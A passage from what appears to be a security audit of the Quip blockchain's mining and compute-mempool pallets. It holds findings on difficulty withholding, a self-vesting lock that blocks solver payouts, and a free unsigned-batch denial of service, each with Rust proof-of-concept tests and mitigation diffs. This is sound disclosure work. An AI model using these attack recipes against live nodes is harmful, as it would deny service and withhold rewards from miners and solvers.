+            set_difficulty_default(DifficultyConfig {
+                min_solutions: 1,
+                max_energy_milli: bar,
+                min_diversity_milli: 0,
+            });
+            let pot = EmissionController::pot(0);
+            let pot_before = Balances::free_balance(pot);
+
+            let rows: &[usize] = if withhold { &[weaker] } else { &[0] };
+            assert_ok!(QuantumPow::submit_proof(
+                RuntimeOrigin::signed(1),
+                proof_for(1, &nodes, &edges, topology_hash, rows)
+            ));
+            QuantumPow::on_finalize(1);
+
+            let recorded = QBlocks::<Test>::get(1).unwrap().energy_milli;
+            let after = difficulty_default().max_energy_milli;
+            let paid = pot_before - Balances::free_balance(pot);
+            (best, energies[weaker], bar, recorded, after, paid)
+        })
+    };
+    let (best, weaker, bar, honest_recorded, honest_after, honest_paid) = run(false);
+    let (_, _, _, cheat_recorded, cheat_after, cheat_paid) = run(true);
+
+    println!("== Phase 1: real submit_proof + on_finalize (mock) ==");
+    println!("miner holds best row {best}, bar {bar}, weaker row {weaker}");
+    println!(
+        "honest  : reveals {honest_recorded}, bar hardens {} -> {honest_after} (step {}), paid {honest_paid}",
+        bar,
+        bar - honest_after
+    );
+    println!(
+        "withheld: reveals {cheat_recorded}, bar hardens {} -> {cheat_after} (step {}), paid {cheat_paid}",
+        bar,
+        bar - cheat_after
+    );
+    assert_eq!(honest_recorded, best);
+    assert_eq!(cheat_recorded, weaker, "chain records the hidden-worse row");
+    assert_eq!(bar - cheat_after, 1, "withheld step equals the 1-milli revealed gap");
+    assert!(bar - honest_after >= 1_000, "honest step is at least one unit");
+    assert_eq!(honest_paid, cheat_paid, "both reveals are paid the same reward");
+
+    // ---------------- Phase 2: one day at live scale ----------------
+    const TARGET: u32 = 100; // QuantumPowTargetProofBlocks
+    const EPOCH: u32 = 100; // QuantumPowEpochLength
+    const DAY: u32 = 14_400; // 6 s blocks
+    const FLOOR: i64 = -14_620_000; // miner's per-block best: lattice point at the hard bound
+    const ABSTAIN: u32 = 697; // blocks the attacker waits after its last win
+    const REWARD_QUIP: i64 = 1; // QuantumPowBlockReward = UNIT
+    const ISING_QUIP_PER_DAY: i64 = 41_096; // 15M QUIP/yr Ising route
+
+    let curve = difficulty::EnergyCurve::new(
+        4_577,
+        41_514,
+        difficulty::CurveC {
+            easy_milli: 700,
+            knee_milli: 725,
+            hard_milli: 750,
+        },
+        &AllowedValueSpec::Set(&[0][..]),
+        &AllowedValueSpec::Set(&[-1_000, 1_000][..]),
+    )
+    .unwrap();
+    assert_eq!(
+        (curve.max_milli, curve.knee_milli, curve.min_milli),
+        (-13_645_856, -14_133_208, -14_620_560)
+    );
+
+    // Even edge count and J = ±1000, h = 0: every energy is a multiple of 2000.
+    let lattice_below = |t: i64| {
+        let e = t.div_euclid(2_000) * 2_000;
+        if e < t { e } else { e - 2_000 }
+    };
+
+    // Returns (wins, largest single hardening step, easiest bar seen).
+    let simulate = |withhold: bool| {
+        let mut base = DifficultyConfig {
+            min_solutions: 5,
+            max_energy_milli: FLOOR,
+            min_diversity_milli: 200,
+        };
+        let mut last: u32 = 1; // a win just happened; bar sits at the miner's floor
+        let (mut wins, mut max_step, mut easiest) = (0u32, 0i64, i64::MIN);
+        for n in 2..=DAY + 1 {
+            // What `current_difficulty_for` / `on_finalize` compute for block n.
+            let active = difficulty::current_difficulty(n, base, last, EPOCH, Some(curve), TARGET);
+            let bar = active.max_energy_milli;
+            easiest = easiest.max(bar);
+            let reveal = if withhold {
+                let e = lattice_below(bar); // weakest energy that still passes
+                let cascading = last == n - 1;
+                (e >= FLOOR && (cascading || n - last >= ABSTAIN)).then_some(e)
+            } else {
+                (FLOOR < bar).then_some(FLOOR) // honest: reveal the best it found
+            };
+            if let Some(energy) = reveal {
+                let seed = (sp_core::H256::from_low_u64_be(n.into()), 1u64, n).encode();
+                let next =
+                    difficulty::adjust_on_proof(active, energy, (n - last).into(), curve, &seed, TARGET);
+                max_step = max_step.max(bar - next.max_energy_milli);
+                base = next;
+                last = n;
+                wins += 1;
+            }
+        }
+        (wins, max_step, easiest)
+    };
+    let (honest_wins, honest_step, honest_easiest) = simulate(false);
+    let (cheat_wins, cheat_step, cheat_easiest) = simulate(true);
+
+    let extra_per_day = i64::from(cheat_wins - honest_wins) * REWARD_QUIP;
+    println!("== Phase 2: one day (14,400 blocks), live Aglais curve, same miner ==");
+    println!(
+        "honest  : {honest_wins} wins ({:.2}% of blocks), max step {honest_step}, easiest bar {honest_easiest}",
+        100.0 * f64::from(honest_wins) / f64::from(DAY)
+    );
+    println!(
+        "withheld: {cheat_wins} wins ({:.2}% of blocks), max step {cheat_step}, easiest bar {cheat_easiest}",
+        100.0 * f64::from(cheat_wins) / f64::from(DAY)
+    );
+    println!(
+        "bar held up to {} milli easier than the miner's real capability",
+        cheat_easiest - FLOOR
+    );
+    println!(
+        "damage at 1 QUIP/win: +{extra_per_day} QUIP/day, +{} QUIP/yr ({:.1}% of the 15M Ising allocation; honest pays {} QUIP/day)",
+        extra_per_day * 365,
+        100.0 * (extra_per_day * 365) as f64 / 15_000_000.0,
+        i64::from(honest_wins) * REWARD_QUIP
+    );
+    println!(
+        "at the 100 QUIP max reward: {} QUIP/day vs {ISING_QUIP_PER_DAY} QUIP/day pot inflow",
+        i64::from(cheat_wins) * 100
+    );
+    assert!(honest_wins >= 100 && honest_wins <= 160, "honest ~1 win per 101 blocks");
+    assert!(cheat_wins >= 20 * honest_wins, "withholding multiplies wins >= 20x");
+    assert!(cheat_step <= 1_300, "withheld steps never exceed the fast-band floor band");
+}
```

<a id="w1-006"></a>

### W1-006: A proposer can keep the solver's solution and lock the reward away forever

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `006-a-proposer-can-keep-the-solver-s-solution-and-lock-the-rewar.md` |

A proposer can keep the solver's solution and lock the reward away forever

#### Summary

A proposer on the compute mempool can lock their own account for free once a solver's solution is accepted. The proposer keeps the solution, the payout can never go through, and the reward the solver earned stays stuck forever.

#### Description

| Actor              | Gets the solution | Pays the reward   | Solver paid |
| ------------------ | ----------------- | ----------------- | ----------- |
| Honest proposer    | yes               | yes               | yes         |
| Malicious proposer | yes               | yes (locked away) | **no**      |

When a job is posted, the reward is reserved inside the proposer's own account ([lib.rs:1200](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L1200)). This reservation checks only the spendable balance and ignores any lock on the account.

At payout, the pallet releases the reserve and sends each winner a normal transfer from the proposer ([lib.rs:704-712](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L704-712)). A normal transfer refuses to move locked funds. If any transfer fails, the whole payout is undone.

Once one solution is accepted, the proposer can no longer reclaim the reward ([lib.rs:756](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/lib.rs#L756)). Paying the winner is the only way to close the order.

The proposer can lock their own account for free by calling `Vesting.vested_transfer` with themselves as the receiver. The vesting pallet never checks that the sender and receiver differ ([vesting/src/lib.rs:553-590](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/vesting/src/lib.rs#L553-L590)). A transfer to yourself returns success without moving money or checking the balance ([impl\_currency.rs:399](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/balances/src/impl_currency.rs#L399)). The schedule is still written, so a lock of `u128::MAX` starting at block `u32::MAX` never unlocks.

From then on, every payout attempt fails. Sending the proposer more money does not help, because no balance can ever exceed the lock. The lock works whether it is added before posting, after the solution arrives, or after the job expires.

The solution is public on chain the moment it is accepted, so the proposer keeps it. An honest proposer pays the same reward, so stiffing the solver costs nothing extra beyond a near-empty throwaway account.

Quip's design notes already accept that a lock can block payout, and say the lock owner must resolve it ([quantum-compute-mempool.md:342-347](https://gitlab.com/quip.network/quip-validator/-/blob/bc4552a2cc6913bd057ecfdf9abc99197393b55c/docs/quantum-compute-mempool.md#L342-347)). Quip's own tests show a payout failing under a lock and succeeding once the lock is removed ([tests.rs:651-736](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/quantum-compute-mempool/src/tests.rs#L651-736)). That assumption held when the notes were written in [MR !100](https://gitlab.com/quip.network/quip-validator/-/merge_requests/100), because the runtime had sudo and no vesting pallet.

[MR !107](https://gitlab.com/quip.network/quip-validator/-/merge_requests/107) added vesting, which made the free self-lock possible, and removed sudo. The council's Root path also cannot remove vesting locks or edit storage directly ([slashing.rs:172-179](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/slashing.rs#L172-179)). Today nobody can remove the lock, and only a runtime upgrade can release the reward.

The same gap also hits honest users with no attacker involved. A holder of a vesting grant can post a job funded by locked tokens, because the reservation ignores the lock. Their solvers then cannot be paid until enough tokens vest, which under the default one year cliff and three year linear schedule ([vesting.rs:8-9](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/vesting.rs#L8-9)) can take years.

#### Impact (Medium)

A proposer can take a solver's work and make sure the earned reward is never paid, at no cost beyond the reward an honest proposer would pay anyway. The reward stays locked forever unless a runtime upgrade releases it, and honest vesting holders can cause the same stuck payout by accident for up to years.

#### Mitigation

- Before reserving in `do_propose_job`, require `reward <= reducible_balance(proposer, Preserve, Polite)`, so the escrow only comes from funds the proposer can actually spend.
- Hold the escrow under a mempool hold reason and pay winners with `transfer_on_hold(..., Restriction::Free, Fortitude::Force)`, so a lock added after posting cannot block payout. Keep the first check, or vesting holders could move locked tokens out through job escrow.
- Switching the payout to `repatriate_reserved` does not fix this, because it also respects locks and silently moves nothing.

#### Proof of Concept

The test runs on the mempool pallet's own mock runtime at commit `28e2436`, with `pallet-vesting` added using the runtime's vesting settings. The proposer self-locks after one accepted solution and before posting a second job, and the second job still collects an accepted solution. `vest`, `vest_other` and a merged schedule leave the lock at `u128::MAX`, and neither a 500,000 top-up nor a root `force_transfer` gets funds out.

At blocks 2 and 1,000, `claim_reward` fails with `Frozen` and `reclaim_order` fails with `NoSolutionsAccepted`, while the solver is never paid. The mock has no council filter, so Quip's own test `council_cannot_force_vesting_directly_or_through_wrappers` ([vesting/tests.rs:345-415](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/vesting/tests.rs#L345-415)) covers the council path. Apply the patch inside `quip-validator` and run `cargo test -p pallet-quantum-compute-mempool poc_self_vested_lock`.

```diff
diff --git a/pallets/quantum-compute-mempool/Cargo.toml b/pallets/quantum-compute-mempool/Cargo.toml
--- a/pallets/quantum-compute-mempool/Cargo.toml
+++ b/pallets/quantum-compute-mempool/Cargo.toml
@@ -30,6 +30,7 @@ sp-runtime.workspace = true
 xqvm = { version = "=0.5.0", default-features = false }
 
 [dev-dependencies]
+pallet-vesting = { default-features = true, workspace = true }
 sp-io = { default-features = true, workspace = true }
 sp-runtime = { default-features = true, workspace = true }
 
diff --git a/pallets/quantum-compute-mempool/src/mock.rs b/pallets/quantum-compute-mempool/src/mock.rs
--- a/pallets/quantum-compute-mempool/src/mock.rs
+++ b/pallets/quantum-compute-mempool/src/mock.rs
@@ -151,6 +151,26 @@ mod runtime {
 
     #[runtime::pallet_index(2)]
     pub type QuantumComputeMempool = pallet_quantum_compute_mempool::Pallet<Test>;
+
+    #[runtime::pallet_index(3)]
+    pub type Vesting = pallet_vesting::Pallet<Test>;
+}
+
+parameter_types! {
+    pub const MinVestedTransfer: Balance = 100;
+    pub UnvestedFundsAllowedWithdrawReasons: frame_support::traits::WithdrawReasons =
+        frame_support::traits::WithdrawReasons::empty();
+}
+
+impl pallet_vesting::Config for Test {
+    type RuntimeEvent = RuntimeEvent;
+    type Currency = Balances;
+    type BlockNumberToBalance = sp_runtime::traits::ConvertInto;
+    type MinVestedTransfer = MinVestedTransfer;
+    type WeightInfo = ();
+    type UnvestedFundsAllowedWithdrawReasons = UnvestedFundsAllowedWithdrawReasons;
+    type BlockNumberProvider = System;
+    const MAX_VESTING_SCHEDULES: u32 = 28;
 }
 
 #[derive_impl(frame_system::config_preludes::TestDefaultConfig)]
diff --git a/pallets/quantum-compute-mempool/src/tests.rs b/pallets/quantum-compute-mempool/src/tests.rs
--- a/pallets/quantum-compute-mempool/src/tests.rs
+++ b/pallets/quantum-compute-mempool/src/tests.rs
@@ -2890,5 +2890,101 @@ fn submission_wrapper_covers_every_full_measured_case_without_double_charging_db
     );
 }
 
+#[test]
+fn poc_self_vested_lock_lets_proposer_block_earned_payout_forever() {
+    use pallet_vesting::VestingInfo;
+
+    new_test_ext().execute_with(|| {
+        let frozen = |who: u64| frame_system::Account::<Test>::get(who).data.frozen;
+        let reward = 100_000;
+        assert_ok!(QuantumComputeMempool::register_solver(
+            RuntimeOrigin::signed(2),
+            MinerType::Cpu
+        ));
+        let spec_id = register_spec();
+        let propose = || {
+            QuantumComputeMempool::propose_job(
+                RuntimeOrigin::signed(1),
+                spec_id,
+                sample_params(),
+                reward,
+                JobMode::Open,
+                RewardResolution::SingleBest,
+                2,
+                1,
+                ResultDelivery::OnChainOnly,
+            )
+        };
+
+        // Order 0: lock after the answer lands. Order 1: lock first, then escrow and get answered anyway.
+        assert_ok!(propose());
+        assert_ok!(QuantumComputeMempool::submit_solution(
+            RuntimeOrigin::signed(2),
+            0,
+            sample_solution()
+        ));
+        assert_ok!(Vesting::vested_transfer(
+            RuntimeOrigin::signed(1),
+            1,
+            VestingInfo::new(u128::MAX, 1, u64::MAX)
+        ));
+        assert_eq!(Balances::free_balance(1), 1_000_000 - reward);
+        assert_eq!(frozen(1), u128::MAX);
+        assert_ok!(propose());
+        assert_ok!(QuantumComputeMempool::submit_solution(
+            RuntimeOrigin::signed(2),
+            1,
+            sample_solution()
+        ));
+        assert_eq!(Balances::reserved_balance(1), 2 * reward);
+
+        run_to_block(2);
+        assert_ok!(Vesting::vest(RuntimeOrigin::signed(1)));
+        assert_ok!(Vesting::vest_other(RuntimeOrigin::signed(4), 1));
+        assert_ok!(Vesting::vested_transfer(
+            RuntimeOrigin::signed(1),
+            1,
+            VestingInfo::new(100, 1, u64::MAX)
+        ));
+        assert_ok!(Vesting::merge_schedules(RuntimeOrigin::signed(1), 0, 1));
+        assert_eq!(frozen(1), u128::MAX);
+        assert_ok!(Balances::transfer_allow_death(
+            RuntimeOrigin::signed(3),
+            1,
+            500_000
+        ));
+        assert_noop!(
+            Balances::force_transfer(RuntimeOrigin::root(), 1, 2, reward),
+            sp_runtime::TokenError::Frozen
+        );
+
+        for at in [2, 1_000] {
+            run_to_block(at);
+            assert_ok!(Vesting::vest_other(RuntimeOrigin::signed(4), 1));
+            for order_id in [0, 1] {
+                assert_eq!(
+                    JobOrders::<Test>::get(order_id).unwrap().status,
+                    OrderStatus::Expired
+                );
+                assert_eq!(OrderFrontRunner::<Test>::get(order_id).unwrap().solver, 2);
+                assert_noop!(
+                    QuantumComputeMempool::claim_reward(RuntimeOrigin::signed(4), order_id),
+                    sp_runtime::TokenError::Frozen
+                );
+                assert_noop!(
+                    QuantumComputeMempool::reclaim_order(RuntimeOrigin::signed(1), order_id),
+                    crate::Error::<Test>::NoSolutionsAccepted
+                );
+            }
+        }
+
+        assert_eq!(frozen(1), u128::MAX);
+        assert_eq!(Balances::reserved_balance(1), 2 * reward);
+        assert_eq!(Balances::free_balance(2), 1_000_000);
+        assert_eq!(Solvers::<Test>::get(2).unwrap().rewards_earned, 0);
+        assert_eq!(crate::ProposerOrders::<Test>::get(1).len(), 2);
+    });
+}
+
 #[path = "vm_tests.rs"]
 mod vm_tests;
```

<a id="w1-007"></a>

### W1-007: QuantumPow submit_proof Weight Expression Eagerly Decodes Topology

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `007-quantumpow-submit-proof-weight-expression-eagerly-decodes-to.md` |

**Report heading.** Anyone can stop nodes from accepting transactions with free fake mining proofs

#### Summary

To price a mining proof, the chain unpacks the entire stored mining puzzle, which is 350 KB on Aglais, and it does so before checking whether the sender pays or may mine at all. An attacker with no account or funds can send unsigned batches of empty proofs that make a node unpack the puzzle tens of thousands of times before rejecting them for free, tying up one of its two transaction checkers for up to 8 seconds per batch. Streaming such batches keeps every targeted node from accepting transactions, including miners' proofs.

#### Description

Quip stores each registered mining puzzle, a topology, as one storage value ([lib.rs#L237-239](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-pow/src/lib.rs#L237-239)). On the live Aglais testnet the default topology has 4,577 nodes and 41,514 edges and takes 350,456 bytes. Reading the value always decodes all of it.

The weight of `submit_proof` reads that whole value only to count its nodes and edges ([lib.rs#L1040-1045](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-pow/src/lib.rs#L1040-1045)):

```rust
let (nodes, edges) = RegisteredTopologies::<T>::get(proof.topology_hash)
    .map(|topology| (topology.nodes.len() as u32, topology.edges.len() as u32))
    .unwrap_or((0, 0));
let solutions = proof.solutions.len() as u32;
<T as Config>::WeightInfo::submit_proof(nodes, edges, solutions)
```

A node computes a transaction's weight before checking anything the sender pays for. `validate_transaction` calls `get_dispatch_info` first and runs the fee, nonce and unsigned checks after it ([executive/src/lib.rs#L981-L995](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/executive/src/lib.rs#L981-L995)). An unsigned transaction is then rejected without a fee, after the decode has already run.

`Utility::batch` gets its weight by asking every inner call for its own ([utility/src/lib.rs#L590-L598](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/utility/src/lib.rs#L590-L598)). An unsigned batch of empty `submit_proof` calls therefore decodes the whole topology once per inner call.

Measured against the runtime built from quip-validator commit `962ea17` on an Apple M4 Pro, each decode costs about 0.11 ms in Wasm:

| Unsigned batch of empty `submit_proof` calls | Size    | Rejected after | Fee |
| -------------------------------------------- | ------- | -------------- | --- |
| 10,922 calls                                 | 1.17 MB | 1.19 s         | 0   |
| 74,500 calls                                 | 7.97 MB | 8.07 s         | 0   |
| 74,500 calls naming an unregistered topology | 7.97 MB | 0.16 s         | 0   |

The transaction pool validates incoming transactions on only two worker threads ([api.rs#L152-L167](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/transaction-pool/src/common/api.rs#L152-L167)). Two such batches occupy both. About 2 MB/s of batches per node keeps them occupied.

New transactions then wait in a queue that all peers share. Once more than 8,192 are waiting, the node ignores new transactions from every peer ([transactions/src/lib.rs#L413-L420](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/network/transactions/src/lib.rs#L413-L420)). Transactions that peers relay to that node, including miners' proofs, are dropped.

The pool does not ban these batches. It bans only transactions it finds invalid, and it rejects an unsigned batch as unknown ([validated\_pool.rs#L457-L461](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/transaction-pool/src/graph/validated_pool.rs#L457-L461)). A peer is banned only after about 372,000 rejected transactions ([transactions/src/lib.rs#L83](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/network/transactions/src/lib.rs#L83), [peer\_store.rs#L43](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/network/src/peer_store.rs#L43)).

The same decode runs in free public queries. A fee estimate (`payment_queryInfo`) computes the weight of any bytes it receives ([transaction-payment/src/lib.rs#L532-L544](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/transaction-payment/src/lib.rs#L532-L544)).

For a 1,000-call batch the fee estimate takes 0.12 s and reports a fee of 0. The difficulty query (`QuantumPowApi_difficulty_for` through `state_call`) decodes the topology on every call ([lib.rs#L1419-1422](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-pow/src/lib.rs#L1419-1422)). That costs 0.24 ms per call, against 0.06 ms for an unregistered hash.

A validator can also deliver the batch in a block it authors. A valid block holds at most 12 inner calls, because each declares 106.7 ms of weight.

A bigger batch fails the block weight check only after all its decodes ([checked\_extrinsic.rs#L116-L120](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/runtime/src/generic/checked_extrinsic.rs#L116-L120)). Every node that imports a block carrying 74,500 calls spends 8.15 s on it before rejecting it.

Both commit `bc4552a`, which the live Aglais node runs (`0.4.0-bc4552a2`, spec 119), and the latest `main` (`034faa2`) have the same weight expression. The public Aglais RPC endpoint serves `state_call`, `payment_queryInfo` and `author_submitExtrinsic`.

#### Impact (Medium)

An attacker with no account or funds can keep every node it reaches from accepting transactions by streaming about 2 MB/s of free batches to each, so miners cannot land proofs and miss qblock rewards, and users, stakers and the compute market cannot transact. A single malicious validator can also make every node spend about 8 seconds on each bad block it authors.

#### Mitigation

- Make the weight of `submit_proof` read no storage: charge the largest allowed topology up front and refund to the registered topology's real dimensions at the end of the call, which already reads it ([lib.rs#L1064-1065](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-pow/src/lib.rs#L1064-1065)). Two existing tests pin the old up-front charge and need the new expectation.

```diff
--- a/pallets/quantum-pow/src/lib.rs
+++ b/pallets/quantum-pow/src/lib.rs
@@ -1037,13 +1037,11 @@ pub mod pallet {
             // cost observed on node02, not a claim of literal O(n·e) complexity.
             // TopologyIndex uses BTreeMap construction and lookups, whose structural
             // behavior is closer to n·log(n) + e·log(n).
-            let (nodes, edges) = RegisteredTopologies::<T>::get(proof.topology_hash)
-                .map(|topology| (topology.nodes.len() as u32, topology.edges.len() as u32))
-                .unwrap_or((0, 0));
+            // No storage read here: charge the largest topology, refund below.
             let solutions = proof.solutions.len() as u32;
-            <T as Config>::WeightInfo::submit_proof(nodes, edges, solutions)
+            <T as Config>::WeightInfo::submit_proof(T::MaxNodes::get(), T::MaxEdges::get(), solutions)
         })]
-        pub fn submit_proof(origin: OriginFor<T>, proof: QuantumProofOf<T>) -> DispatchResult {
+        pub fn submit_proof(origin: OriginFor<T>, proof: QuantumProofOf<T>) -> DispatchResultWithPostInfo {
             let who = ensure_signed(origin)?;
             ensure!(
                 Miners::<T>::contains_key(&who),
@@ -1154,7 +1152,13 @@ pub mod pallet {
                 valid_solution_count: validation.valid_solution_count,
             });
 
-            Ok(())
+            // Refund to the registered topology's real dimensions.
+            Ok(Some(<T as Config>::WeightInfo::submit_proof(
+                topology.nodes.len() as u32,
+                topology.edges.len() as u32,
+                proof.solutions.len() as u32,
+            ))
+            .into())
         }
 
         /// Add a registered topology to the mineable whitelist. Root only.
```

- Stop the difficulty query from decoding the full topology: store each topology's node and edge counts and its h and J value sets in a small separate entry at registration, read that in `energy_curve_for` ([lib.rs#L1419-1422](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-pow/src/lib.rs#L1419-1422)), and backfill it for the topology already registered.

#### Proof of Concept

Save the test below as `runtime/tests/topology_decode_poc.rs` in [quip-validator](https://gitlab.com/quip.network/quip-validator) at commit `962ea17`. It runs the compiled runtime through `sc_executor::WasmExecutor`, the executor the node uses, with its default heap, and makes the node's own runtime calls. Root registers a topology with the live Aglais shape, then the test validates unsigned batches the way the transaction pool does, asks for a fee estimate and the difficulty, and builds and imports blocks the way an author and its peers do.

```rust
//! A fee-free unsigned batch of empty `QuantumPow::submit_proof` calls makes a
//! node decode the whole registered topology once per inner call before it
//! rejects the batch.
//!
//! The test runs the compiled Wasm runtime through `sc_executor::WasmExecutor`,
//! the executor the node uses, with the node's default heap. It makes the
//! node's own runtime calls: the transaction pool's
//! `TaggedTransactionQueue_validate_transaction`, the fee estimate
//! `TransactionPaymentApi_query_info`, the `QuantumPowApi_difficulty_for`
//! query, and block building and import. Root registers a topology with the
//! live Aglais shape: 4,577 nodes and 41,514 edges, 350,456 bytes encoded.

use codec::{Decode, Encode};
use quantum_validation::AllowedValueSpec;
use quip_protocol_runtime::{
    Address, Balance, Block, Header, Runtime, RuntimeCall, RuntimeGenesisConfig, RuntimeOrigin,
    Signature, TxExtension, UncheckedExtrinsic, SLOT_DURATION, WASM_BINARY,
};
use sc_executor::WasmExecutor;
use sp_consensus_babe::{
    digests::{PreDigest, SecondaryPlainPreDigest},
    Slot, BABE_ENGINE_ID,
};
use sp_core::{
    traits::{CallContext, CodeExecutor, RuntimeCode, WrappedRuntimeCode},
    H256, U256,
};
use sp_io::{SubstrateHostFunctions, TestExternalities};
use sp_runtime::{
    generic,
    traits::Header as _,
    transaction_validity::{
        InvalidTransaction, TransactionSource, TransactionValidity, TransactionValidityError,
        UnknownTransaction,
    },
    ApplyExtrinsicResult, BuildStorage, Digest, DigestItem, DispatchError, StateVersion, Storage,
};
use std::time::Instant;

type Executor = WasmExecutor<SubstrateHostFunctions>;

/// A round batch size that pool validation and block import both still decode
/// with the default heap (about 8 MB).
const BIG: usize = 74_500;

/// One runtime API call, made the way the node makes it.
fn try_call(
    executor: &Executor,
    state: &mut TestExternalities,
    method: &str,
    data: &[u8],
    context: CallContext,
) -> Result<Vec<u8>, String> {
    // The node caches the code hash, so hash the 9 MB runtime only once.
    static CODE_HASH: std::sync::OnceLock<Vec<u8>> = std::sync::OnceLock::new();
    let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
    let fetcher = WrappedRuntimeCode(wasm.into());
    let code = RuntimeCode {
        code_fetcher: &fetcher,
        heap_pages: None, // no `:heappages` override, as on the chain
        hash: CODE_HASH.get_or_init(|| sp_core::blake2_256(wasm).to_vec()).clone(),
    };
    let (result, native) = executor.call(&mut state.ext(), &code, method, data, context);
    assert!(!native, "{method} must run in Wasm");
    result.map_err(|error| error.to_string())
}

/// The same call, also returning its wall-clock time in seconds.
fn timed(
    executor: &Executor,
    state: &mut TestExternalities,
    method: &str,
    data: &[u8],
    context: CallContext,
) -> (Result<Vec<u8>, String>, f64) {
    let start = Instant::now();
    let out = try_call(executor, state, method, data, context);
    (out, start.elapsed().as_secs_f64())
}

/// A graph with the live Aglais shape: nodes 0..4,577 and 41,514 distinct
/// edges `(i, i + d)`.
fn aglais_shape() -> (Vec<u32>, Vec<(u32, u32)>) {
    const NODES: u32 = 4_577;
    const EDGES: usize = 41_514;
    let nodes: Vec<u32> = (0..NODES).collect();
    let mut edges = Vec::with_capacity(EDGES);
    'fill: for d in 1..NODES {
        for i in 0..NODES - d {
            edges.push((i, i + d));
            if edges.len() == EDGES {
                break 'fill;
            }
        }
    }
    (nodes, edges)
}

/// `QuantumPow::submit_proof` with no solutions, 107 bytes encoded. Its
/// dispatch body would reject it, but the body never runs.
fn empty_proof(topology_hash: H256) -> RuntimeCall {
    pallet_quantum_pow::Call::<Runtime>::submit_proof {
        proof: pallet_quantum_pow::types::QuantumProof {
            topology_hash,
            nonce: U256::zero(),
            salt: [0x5A; 32],
            solutions: Default::default(),
            device_access_time_us: 0,
        },
    }
    .into()
}

/// An unsigned `Utility::batch` of `n` empty proofs: no account, no
/// signature, no fee.
fn bare_batch(topology_hash: H256, n: usize) -> UncheckedExtrinsic {
    let calls = vec![empty_proof(topology_hash); n];
    bare(pallet_utility::Call::<Runtime>::batch { calls }.into())
}

fn bare(call: RuntimeCall) -> UncheckedExtrinsic {
    generic::UncheckedExtrinsic::<Address, RuntimeCall, Signature, TxExtension>::new_bare(call)
        .into()
}

/// A BABE author's header for block 1: a slot pre-digest.
fn header_for(parent: H256) -> Header {
    let pre_digest = PreDigest::SecondaryPlain(SecondaryPlainPreDigest {
        authority_index: 0,
        slot: Slot::from(1),
    });
    Header::new(
        1,
        H256::zero(),
        H256::zero(),
        parent,
        Digest {
            logs: vec![DigestItem::PreRuntime(BABE_ENGINE_ID, pre_digest.encode())],
        },
    )
}

fn timestamp() -> UncheckedExtrinsic {
    bare(pallet_timestamp::Call::<Runtime>::set { now: SLOT_DURATION }.into())
}

#[test]
#[allow(non_snake_case)]
fn test_POC_FreeProofBatchDecodesTopologyPerCall() {
    let executor = Executor::builder().build();

    // Setup: root registers one topology of the live shape, as the documented
    // procedure does. It becomes the default and is mineable.
    let genesis: Storage = RuntimeGenesisConfig::default()
        .build_storage()
        .expect("genesis builds");
    let mut base = TestExternalities::new(genesis);
    let (nodes, edges) = aglais_shape();
    let (topology_hash, stored) = base.execute_with(|| {
        pallet_quantum_pow::Pallet::<Runtime>::register_topology(
            RuntimeOrigin::root(),
            nodes.try_into().unwrap(),
            edges.try_into().unwrap(),
            AllowedValueSpec::Set(vec![0].try_into().unwrap()),
            AllowedValueSpec::Set(vec![-1_000, 1_000].try_into().unwrap()),
            AllowedValueSpec::Set(vec![-1_000, 1_000].try_into().unwrap()),
        )
        .expect("root registers the topology");
        let hash = pallet_quantum_pow::DefaultTopology::<Runtime>::get().expect("default set");
        let value = pallet_quantum_pow::RegisteredTopologies::<Runtime>::get(hash).unwrap();
        (hash, value.encoded_size())
    });
    base.commit_all().expect("commit");
    let (raw, root) = base.into_raw_snapshot();
    let fresh = || TestExternalities::from_raw_snapshot(raw.clone(), root, StateVersion::V1);
